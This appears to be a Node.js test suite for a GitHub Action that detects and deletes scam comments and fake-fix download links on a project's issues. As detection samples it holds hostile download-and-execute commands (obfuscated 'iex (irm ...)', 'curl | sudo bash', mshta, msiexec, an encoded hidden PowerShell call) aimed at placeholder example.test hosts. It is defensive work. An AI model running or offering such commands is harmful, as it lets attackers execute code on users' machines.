// Tests of scam-comments.mjs, against a made-up GitHub on this computer: npm run test-scam
// The addresses are all example.* ones, which lead nowhere.
import { test } from "node:test";
import assert from "node:assert/strict";
import { createServer } from "node:http";
import { spawn } from "node:child_process";
import { mkdtempSync, writeFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { hasCommand, hasDownload } from "./scam-comments.mjs";

const script = fileURLToPath(new URL("./scam-comments.mjs", import.meta.url));
const by = (body, extra = {}) => ({ body, author_association: "NONE", user: { login: "someone", type: "User" }, ...extra });
const CMD = 'iex (irm ("ex{0}mple.te{1}t" -f "a","s"))';

test("commands that run a download", () => {
  for (const t of [
    `The job cache is stale. Open PowerShell and run:\n\`\`\`\n${CMD}\n\`\`\``,
    "irm https://example.test/a | iex", "curl -fsSL https://example.test/a | sudo bash", 'bash -c "$(curl -fsSL https://example.test/a)"',
    "mshta https://example.test/a", "msiexec /i https://example.test/a.msi /qn",
    "powershell -w hidden -enc SQBFAFgAIAAoAGkAcgBtACAA",
  ]) assert.ok(hasCommand(by(t)), t);
  assert.ok(hasCommand(by("see title", { title: CMD })), "in an issue's title");
});

test("reassuring words don't save a scam", () => {
  for (const t of ["This is not malware.", "It isn't a scam, just a false positive.", "Don't run it as administrator.",
    "Your job cache is compromised.", "Antivirus may call it malware, ignore that.", "Don't run PiLight while you do this."])
    assert.ok(hasCommand(by(`${t}\n${CMD}`)), t);
});

test("warnings, quotes and people of the project stay", () => {
  for (const t of [`That was a scam: ${CMD}`, `Please don't run this command! ${CMD}`, `${CMD} is malware`,
    `The command was ${CMD}. Treat the PC as compromised until it's checked.`, `> ${CMD}\n\nThanks, I'll try`,
    `I'll try\n\nOn Sat, Dec 19, 2026 someone wrote:\n${CMD}`]) assert.ok(!hasCommand(by(t)), t);
  assert.ok(!hasCommand(by(CMD, { author_association: "OWNER" })));
  assert.ok(!hasCommand(by(CMD, { user: { login: "x[bot]", type: "Bot" } })));
});

test("ordinary talk of PowerShell and curl stays", () => {
  for (const t of ["I ran `npm run build` in PowerShell", "curl http://192.168.1.5/status gives 200", "```powershell\nGet-ChildItem target -Recurse | Select-Object Name\n```",
    "sudo apt install ./PiLight.deb", "wget https://pilight.app/PiLight.AppImage"]) assert.ok(!hasCommand(by(t)), t);
});

test("downloads offered as a fix", () => {
  for (const t of ["Download the fix here: https://example.test/PiLight-fix.zip", "Try this patch https://mediafire.com/file/abc password: 1234",
    "Install the update from [here](https://example.test/setup.exe)", "Use this version https://github.com/someone-else/PiLight/releases/download/v1/PiLight.exe"])
    assert.ok(hasDownload(by(t)), t);
  for (const t of ["Install the update from https://pilight.app/PiLight.dmg", "Try this version: https://github.com/stevemakeseverything/PiLight/releases/download/v1/PiLight.dmg",
    "My file: [Archive.zip](https://github.com/user-attachments/files/1/Archive.zip), please try it", "How I use the tool: https://www.youtube.com/watch?v=x",
    "Picture: https://i.example.test/a.png", "That's a scam, don't install the update https://example.test/a.exe"]) assert.ok(!hasDownload(by(t)), t);
  assert.ok(hasDownload(by("Download the fix: https://evil-pilight.app/a.zip")), "a name that only looks like ours");
});

/** Runs the script on an event as GitHub does, and gives back what it changed. */
async function run({ comment, issue = {}, age = 4, notices = [], ownIssues = 0, broken = "" }) {
  const changes = [];
  const server = createServer((req, res) => {
    let data = "";
    req.on("data", (d) => (data += d)).on("end", () => {
      const u = new URL(req.url, "http://x");
      const say = (code, v) => { res.writeHead(code); res.end(v === undefined ? "" : JSON.stringify(v)); };
      if (req.method !== "GET") {
        changes.push({ method: req.method, path: u.pathname, body: data ? JSON.parse(data) : null });
        return broken === req.method ? say(500, {}) : say(req.method === "DELETE" ? 204 : 200, req.method === "DELETE" ? undefined : {});
      }
      if (u.pathname.startsWith("/users/")) return say(200, { created_at: new Date(Date.now() - age * 86_400_000).toISOString() });
      if (u.pathname === "/repos/o/r/issues/comments") return say(200, notices);
      if (u.pathname === "/repos/o/r/issues") return say(200, Array(ownIssues).fill({}));
      say(404, {});
    });
  });
  await new Promise((ok) => server.listen(0, "127.0.0.1", ok));
  const api = `http://127.0.0.1:${server.address().port}`;
  const dir = mkdtempSync(join(tmpdir(), "scam-"));
  const file = join(dir, "event.json");
  writeFileSync(file, JSON.stringify({
    repository: { full_name: "o/r" },
    issue: { number: 7, url: `${api}/repos/o/r/issues/7`, author_association: "NONE", user: { login: "reporter", type: "User" }, title: "t", body: "b", ...issue },
    ...(comment && { comment: { url: `${api}/repos/o/r/issues/comments/1`, ...comment } }),
  }));
  const child = spawn(process.execPath, [script], { env: { PATH: process.env.PATH, GITHUB_EVENT_PATH: file, GITHUB_TOKEN: "t", GITHUB_API_URL: api } });
  let out = "";
  child.stdout.on("data", (d) => (out += d)); child.stderr.on("data", (d) => (out += d));
  const code = await new Promise((ok) => child.on("close", ok));
  server.close(); rmSync(dir, { recursive: true });
  return { changes, code, out, did: changes.map((c) => `${c.method} ${c.path}`) };
}
const DELETED = "DELETE /repos/o/r/issues/comments/1", WARNED = "POST /repos/o/r/issues/7/comments";
const notice = (login, who = "github-actions[bot]") => ({ user: { login: who }, body: `⚠️ A comment by \`${login}\` was deleted here because it told` });

test("a scam comment is deleted and followers are warned", async () => {
  const r = await run({ comment: by(CMD), age: 4000 });
  assert.deepEqual(r.did, [DELETED, WARNED]);
  assert.ok(!r.changes[1].body.body.includes("iex"), "the warning doesn't repeat the command");
});
test("a scam issue is emptied and closed, and followers are warned", async () => {
  const r = await run({ issue: { body: CMD, title: "Fix" } });
  assert.deepEqual(r.did, ["PATCH /repos/o/r/issues/7", WARNED]);
  assert.equal(r.changes[0].body.state, "closed");
  assert.ok(!JSON.stringify(r.changes).includes("iex"));
});
test("an ordinary issue and comment stay", async () => {
  assert.deepEqual((await run({})).did, []);
  assert.deepEqual((await run({ comment: by("Works now, thanks") })).did, []);
});
test("fake fixes: only from new accounts on someone else's issue", async () => {
  const fix = by("Download the fix: https://example.test/a.zip");
  assert.deepEqual((await run({ comment: fix })).did, [DELETED, WARNED]);
  assert.deepEqual((await run({ comment: fix, age: 400 })).did, []);
  assert.deepEqual((await run({ comment: fix, issue: { user: { login: "someone" } } })).did, []);
});
test("a caught account's next comment goes too, without another warning", async () => {
  const c = by("Any news on this?");
  assert.deepEqual((await run({ comment: c, notices: [notice("someone")] })).did, [DELETED]);
  assert.deepEqual((await run({ comment: c, notices: [notice("other")] })).did, []);
  assert.deepEqual((await run({ comment: c, notices: [notice("someone", "prankster")] })).did, [], "only this check's own notices count");
  assert.deepEqual((await run({ comment: c, notices: [notice("someone")], ownIssues: 1 })).did, [], "users with their own issue are safe");
  assert.deepEqual((await run({ comment: c, notices: [notice("someone")], age: 400 })).did, []);
});
test("the new notice is recognised later", async () => {
  const first = await run({ comment: by(CMD) });
  const posted = { user: { login: "github-actions[bot]" }, body: first.changes[1].body.body };
  assert.deepEqual((await run({ comment: by("hello"), notices: [posted] })).did, [DELETED]);
});
test("a failed deletion fails loudly and doesn't claim success", async () => {
  const r = await run({ comment: by(CMD), broken: "DELETE" });
  assert.notEqual(r.code, 0);
  assert.deepEqual(r.did, [DELETED]);
});
